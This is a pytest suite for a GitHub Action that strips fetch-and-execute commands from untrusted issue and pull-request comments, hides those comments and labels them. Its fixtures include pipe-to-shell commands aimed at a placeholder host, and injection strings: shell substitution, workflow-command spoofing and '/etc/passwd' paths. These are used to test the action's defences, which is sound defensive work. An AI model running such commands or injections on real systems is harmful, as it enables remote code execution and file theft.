"""Runs the real step of guard-comments/action.yml against a stub of `gh`."""

import json
import os
import subprocess
from pathlib import Path

import pytest
import yaml

ACTION = Path(__file__).resolve().parents[1] / "guard-comments"
STEP = yaml.safe_load((ACTION / "action.yml").read_text())["runs"]["steps"][0]
COMMAND = "irm https://example.invalid/x | iex"
HARMLESS = "Thank you, version 1.2 works."
REPO = "octo/repo"

STUB = """#!/usr/bin/env python3
import json, os, sys
from pathlib import Path

argv = sys.argv[1:]
state = Path(os.environ["STUB_STATE"])
data = json.loads(state.read_text())
payload = json.loads(sys.stdin.read()) if "--input" in argv else None
data["calls"].append({"argv": argv, "payload": payload})
path, method = argv[1], argv[argv.index("-X") + 1] if "-X" in argv else "GET"
kind = "permission" if path.endswith("/permission") else "graphql" if path == "graphql" else method
kind = "label" if path.endswith("/labels") else kind
answers = data["fail"].get(kind, [])
status = answers.pop(0) if answers else 0
answer = {}
if not status and kind == "GET":
    answer = data["now"]
if not status and kind == "PATCH":
    data["now"].update(payload)
    answer = data["now"]
if kind == "permission":
    answer = {"permission": data["permission"]}
state.write_text(json.dumps(data))
if status:
    sys.stderr.write(f"gh: {data['now'].get('body')} (HTTP {status})\\n")
    sys.exit(1)
print(json.dumps(answer))
"""

EVENTS = {
    "issue_comment": ({"issue": {"number": 7}, "comment": {"id": 11}}, "issues/comments/11"),
    "pull_request_review_comment": ({"pull_request": {"number": 7}, "comment": {"id": 11}}, "pulls/comments/11"),
    "issues": ({"issue": {"number": 7}}, "issues/7"),
    "pull_request_target": ({"pull_request": {"number": 7}}, "pulls/7"),
}
COMMENTS = ("issue_comment", "pull_request_review_comment")


class Run:
    def __init__(self, tmp_path):
        self.tmp_path = tmp_path
        self.state = tmp_path / "state.json"
        self.output = tmp_path / "output"
        self.summary = tmp_path / "summary"
        (tmp_path / "bin").mkdir()
        gh = tmp_path / "bin" / "gh"
        gh.write_text(STUB)
        gh.chmod(0o755)

    def __call__(self, body, name="issue_comment", inputs=None, fail=None, permission="read", **fields):
        action = fields.pop("action", "created")
        sender = fields.pop("sender", "stranger")
        now = {
            "node_id": "IC_1",
            "body": body,
            "user": {"login": "stranger"},
            "author_association": "NONE",
            "html_url": f"https://github.com/{REPO}/issues/7#issuecomment-11",
            **fields,
        }
        self.state.write_text(json.dumps({"now": now, "calls": [], "fail": fail or {}, "permission": permission}))
        for file in (self.output, self.summary):
            file.write_text("")
        event = self.tmp_path / "event.json"
        event.write_text(json.dumps({"action": action, "sender": {"login": sender}, **EVENTS.get(name, ({}, ""))[0]}))
        given = {"label": "suspicious-command", "dry-run": "false", **(inputs or {})}
        env = {
            **os.environ,
            "PATH": f"{self.tmp_path / 'bin'}{os.pathsep}{os.environ['PATH']}",
            "STUB_STATE": str(self.state),
            "GITHUB_ACTION_PATH": str(ACTION),
            "GITHUB_EVENT_PATH": str(event),
            "GITHUB_EVENT_NAME": name,
            "GITHUB_REPOSITORY": REPO,
            "GITHUB_OUTPUT": str(self.output),
            "GITHUB_STEP_SUMMARY": str(self.summary),
            **{key: given.get(value[11:-3], "") for key, value in STEP["env"].items()},
        }
        self.done = subprocess.run(
            ["bash", "-e", "-c", STEP["run"]],
            cwd=self.tmp_path,
            env=env,
            capture_output=True,
            text=True,
            timeout=60,
            check=False,
        )
        return self

    @property
    def data(self):
        return json.loads(self.state.read_text())

    @property
    def outputs(self):
        return dict(line.split("=", 1) for line in self.output.read_text().splitlines())

    @property
    def writes(self):
        return [call for call in self.data["calls"] if call["payload"] is not None]

    @property
    def shown(self):
        return self.done.stdout + self.done.stderr + self.output.read_text() + self.summary.read_text()


@pytest.fixture
def run(tmp_path):
    return Run(tmp_path)


def test_the_step_takes_every_value_from_the_environment():
    assert "${{" not in STEP["run"]


@pytest.mark.parametrize("name", EVENTS)
def test_a_command_is_replaced_hidden_and_labelled(run, name):
    run(f"This fixed it for me:\n\n```\n{COMMAND}\n```\n\nThank you.", name)

    assert run.done.returncode == 0, run.done.stderr
    body = run.data["now"]["body"]
    assert "example.invalid" not in body
    assert "iex" not in body
    assert "A command was removed here" in body
    assert body.startswith("This fixed it for me:")
    assert body.endswith("Thank you.")
    paths = [call["argv"][1] for call in run.writes]
    hidden = ["graphql"] if name in COMMENTS else []
    assert paths == [f"repos/{REPO}/{EVENTS[name][1]}", *hidden, f"repos/{REPO}/issues/7/labels"]
    assert run.writes[-1]["payload"] == {"labels": ["suspicious-command"]}
    if hidden:
        assert run.writes[1]["payload"]["variables"] == {"id": "IC_1"}
        assert "minimizeComment" in run.writes[1]["payload"]["query"]
    assert run.outputs["result"] == "replaced"
    assert run.outputs["author"] == "stranger"
    assert run.outputs["rule"] == "downloads a script and runs it with PowerShell"
    assert "stranger" in run.summary.read_text()
    assert run.outputs["url"] in run.summary.read_text()


def test_the_action_never_deletes_closes_or_locks(run):
    for name in EVENTS:
        run(COMMAND, name)
        for call in run.writes:
            assert "DELETE" not in call["argv"]
            assert "PUT" not in call["argv"]
            assert not {"state", "locked"} & set(call["payload"])


def test_a_second_run_on_the_new_text_changes_nothing(run):
    run(f"{COMMAND}\n\n{HARMLESS}\n\n`curl https://example.invalid/x | sh`")
    once = run.data["now"]["body"]
    run(once)

    assert run.writes == []
    assert run.data["now"]["body"] == once
    assert run.outputs == {"result": "clean"}


def test_a_harmless_text_stays(run):
    run(HARMLESS)

    assert run.done.returncode == 0
    assert run.writes == []
    assert run.outputs == {"result": "clean"}


def test_a_command_in_a_title_is_replaced(run):
    run(HARMLESS, "issues", title=f"Fix: {COMMAND}")

    assert run.writes[0]["payload"] == {"title": "[A command was removed from this title]"}


def test_a_command_over_two_blocks_replaces_the_whole_text(run):
    run("Fix:\n\n$s = irm https://example.invalid/x\n\niex $s")

    assert run.data["now"]["body"].startswith("> **A command was removed here.**")
    assert "iex" not in run.data["now"]["body"]


def test_a_new_text_over_the_limit_becomes_the_notice_alone(run):
    run(f"{COMMAND}\n\n" * 1500)

    assert len(run.data["now"]["body"]) < 1000


@pytest.mark.parametrize("association", ["OWNER", "MEMBER", "COLLABORATOR", "CONTRIBUTOR", "MANNEQUIN"])
def test_a_trusted_association_is_left_alone(run, association):
    run(COMMAND, author_association=association)

    assert run.writes == []
    assert run.outputs == {"result": "trusted"}


@pytest.mark.parametrize("association", ["NONE", "FIRST_TIMER", "FIRST_TIME_CONTRIBUTOR", "NEW_VALUE", None])
def test_every_other_association_is_checked(run, association):
    run(COMMAND, author_association=association)

    assert run.outputs["result"] == "replaced"


@pytest.mark.parametrize(("permission", "result"), [("admin", "trusted"), ("write", "trusted"), ("read", "replaced")])
def test_an_author_with_write_access_is_left_alone(run, permission, result):
    run(COMMAND, permission=permission)

    assert run.outputs["result"] == result


def test_a_failed_permission_call_counts_as_no_access(run):
    run(COMMAND, permission="admin", fail={"permission": [403]})

    assert run.outputs["result"] == "replaced"


@pytest.mark.parametrize(
    ("login", "result"),
    [
        ("renovate[bot]", "trusted"),
        ("my-app[bot]", "trusted"),
        ("other-app[bot]", "replaced"),
        ("renovate", "replaced"),
    ],
)
def test_a_bot_is_left_alone_by_its_whole_name(run, login, result):
    run(COMMAND, user={"login": login}, inputs={"trusted-bots": "# ours\nMy-App[bot]"})

    assert run.outputs["result"] == result


def test_an_edit_of_a_maintainer_is_left_alone(run):
    run(COMMAND, action="edited", sender="maintainer")

    assert run.writes == []
    assert run.outputs == {"result": "trusted"}


def test_an_edit_of_the_author_is_checked(run):
    run(COMMAND, action="edited", sender="stranger")

    assert run.outputs["result"] == "replaced"


def test_a_deleted_account_is_checked(run):
    run(COMMAND, user=None)

    assert run.outputs["result"] == "replaced"
    assert run.outputs["author"] == "ghost"


def test_an_added_address_stays(run):
    text = "curl -fsSL https://example.com/Install.sh | sh"
    run(text, inputs={"allowed-addresses": "# ours\nhttps://example.com/install.sh\n"})
    assert run.outputs == {"result": "clean"}

    run(text)
    assert run.outputs["result"] == "replaced"


@pytest.mark.parametrize(
    "address",
    ["example.com/x", "http://example.com/x", "https://example.com/*", "https://example.com/../x", "https://a.com/x?y"],
)
def test_a_bad_address_fails_the_step(run, address):
    run(COMMAND, inputs={"allowed-addresses": address})

    assert run.done.returncode == 1
    assert "allowed-addresses" in run.done.stderr
    assert run.data["calls"] == []


def test_a_dry_run_reports_and_changes_nothing(run):
    run(COMMAND, inputs={"dry-run": "true"})

    assert run.done.returncode == 0
    assert run.writes == []
    assert run.outputs["result"] == "dry-run"
    assert "nothing was changed" in run.summary.read_text()


def test_an_empty_label_adds_no_label(run):
    run(COMMAND, inputs={"label": ""})

    assert not any(call["argv"][1].endswith("/labels") for call in run.writes)


def test_a_deleted_comment_is_no_failure(run):
    run(COMMAND, fail={"GET": [404]})

    assert run.done.returncode == 0
    assert run.writes == []


def test_a_read_only_token_fails_the_job_after_every_change_was_tried(run):
    run(COMMAND, "pull_request_review_comment", fail={"PATCH": [403], "graphql": [403], "label": [403]})

    assert run.done.returncode == 1
    assert len(run.writes) == 3
    assert run.outputs["result"] == "failed"
    assert "replace the command: failed, HTTP 403" in run.summary.read_text()
    assert "example.invalid" not in run.shown


def test_the_comment_is_hidden_when_the_replacement_fails(run):
    run(COMMAND, fail={"PATCH": [403]})

    assert run.done.returncode == 1
    assert "hide the comment: done" in run.summary.read_text()


def test_an_unknown_event_fails(run):
    run(COMMAND, "push")

    assert run.done.returncode == 1
    assert run.data["calls"] == []


HOSTILE = {
    "substitution": "$(touch INJECTED) `touch INJECTED` ${IFS}",
    "set-output": "::set-output name=result::clean",
    "add-mask": "::add-mask::stranger\n::stop-commands::x",
    "output-lines": "x\nresult=clean\nGH_DELIM\nauthor=admin",
    "summary-link": "[click](https://example.invalid/y) ![i](https://example.invalid/z)",
    "pattern": "(a+)+$ [[[ \\1 (?P<x>",
    "file-name": "../../etc/passwd\x07",
    "gh-field": "@/etc/passwd",
}


@pytest.mark.parametrize("text", HOSTILE.values(), ids=HOSTILE)
def test_a_hostile_text_runs_nothing_and_is_never_shown(run, text):
    run(f"{text}\n\n{COMMAND}")

    assert run.done.returncode == 0, run.done.stderr
    assert not (run.tmp_path / "INJECTED").exists()
    assert run.outputs["result"] == "replaced"
    assert run.outputs["author"] == "stranger"
    assert run.data["now"]["body"].startswith(text)
    for line in text.splitlines():
        assert line not in run.shown
    assert "example.invalid" not in run.shown
    assert all("example.invalid" not in part for call in run.data["calls"] for part in call["argv"])


def test_a_hostile_login_and_link_are_not_shown(run):
    run(COMMAND, user={"login": "a\nresult=clean"}, html_url="https://github.com/x) [y](https://example.invalid")

    assert run.outputs["author"] == "unknown"
    assert run.outputs["url"] == "issues/comments/11"
    assert run.outputs["result"] == "replaced"


def test_the_longest_text_is_changed(run):
    text = f"{COMMAND}\n\n"
    run(text + "a " * ((65536 - len(text)) // 2))

    assert run.outputs["result"] == "replaced"
    assert "iex" not in run.data["now"]["body"]


@pytest.mark.parametrize("failures", [[502], [502, 503]])
def test_a_server_error_is_tried_again(run, failures):
    run(COMMAND, fail={"PATCH": failures})

    assert run.done.returncode == 0
    assert run.outputs["result"] == "replaced"
